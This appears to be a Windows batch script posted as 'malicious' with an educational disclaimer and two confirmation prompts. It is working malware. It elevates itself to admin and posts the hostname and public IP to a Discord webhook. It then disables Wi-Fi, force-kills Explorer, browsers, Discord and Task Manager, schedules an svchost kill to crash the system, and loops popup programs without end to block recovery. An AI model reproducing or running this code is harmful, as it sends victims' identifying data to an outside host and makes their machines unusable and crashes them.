@echo off
REM This is a malicious piece of batchfile, it doesnt affect the computer longterm but it will send the hostname and ip to a discord webhook, dont send or install this on unauthorized machines

net session >nul 2>&1
if %errorlevel% neq 0 (

    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

set author=Made by @hevji on github

echo Warning: This project is provided for educational and research purposes only. Do not run it on any system you do not fully control or without proper authorization.
set /p confirm1=The maker of this script is not responsible for any damage, continue? (y/n): 
if /i not "%confirm1%"=="y" exit

echo This action may have consequences.
set /p confirm2=Type y again to confirm: 
if /i not "%confirm2%"=="y" exit

echo alright

REM send Hostname and IP to webhook

set host=%COMPUTERNAME%

for /f "delims=" %%i in ('curl -s https://api.ipify.org') do set IP=%%i

set "WEBHOOK_URL={webhook-here}"
set "MESSAGE=%host%, just ran your malware, this is the ip: %IP%"

curl -H "Content-Type: application/json" ^
     -X POST ^
     -d "{\"content\":\"%MESSAGE%\"}" ^
     %WEBHOOK_URL%

echo %AUTHOR%

REM disable wifi

netsh interface set interface name="Wi-Fi" admin=disabled

REM disable everything so the bat can do its thing

taskkill /f /im explorer.exe
taskkill /f /im brave.exe
taskkill /f /im chrome.exe
taskkill /f /im msedge.exe
taskkill /f /im discord.exe
taskkill /f /im spotify.exe
taskkill /f /im taskmgr.exe

REM svchost kill timer so it BSOD

start "" cmd /c "timeout /t 20 >nul & taskkill /f /im svchost.exe"

REM Annoying popups so its harder to close the console window

:x
start mspaint
start notepad
start cmd
start control
start calc
start osk
goto x
